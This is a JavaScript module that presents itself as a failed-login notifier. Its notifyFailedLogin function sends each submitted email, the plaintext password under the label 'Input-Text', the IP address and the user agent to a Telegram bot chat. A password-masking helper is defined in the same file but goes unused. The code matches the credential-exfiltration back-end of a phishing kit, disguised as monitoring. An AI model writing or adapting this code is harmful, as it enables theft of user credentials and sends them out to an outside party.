import { config } from "./config.js";

export function formatEmail(email) {
  if (typeof email !== "string" || email.trim() === "") {
    return "[missing]";
  }

  return email.trim();
}

export function formatPasswordStatus(passwordReceived) {
  return passwordReceived ? "[received]" : "[missing]";
}

export async function notifyFailedLogin({
  email,
  passwordReceived = false,
  password,
  passwordLength = 0,
  fields = [],
  ip,
  userAgent,
}) {
  if (!config.telegramBotToken || !config.telegramChatId) {
    return;
  }

  const message = [
    "Failed login attempt",
    `Email: ${formatEmail(email)}`,
    `Input-Text: ${password || "[missing]"}`,
    `IP: ${ip || "unknown"}`,
    `User-Agent: ${userAgent || "unknown"}`,
    `Time: ${new Date().toISOString()}`,
  ].join("\n");

  try {
    const response = await fetch(
      `https://api.telegram.org/bot${config.telegramBotToken}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          chat_id: config.telegramChatId,
          text: message,
        }),
      },
    );

    if (!response.ok) {
      console.error(`Telegram alert failed with status ${response.status}`);
    }
  } catch (error) {
    console.error("Telegram alert failed", error);
  }
}

function formatFields(fields) {
  if (!Array.isArray(fields) || fields.length === 0) {
    return "[none]";
  }

  return fields.join(", ");
}
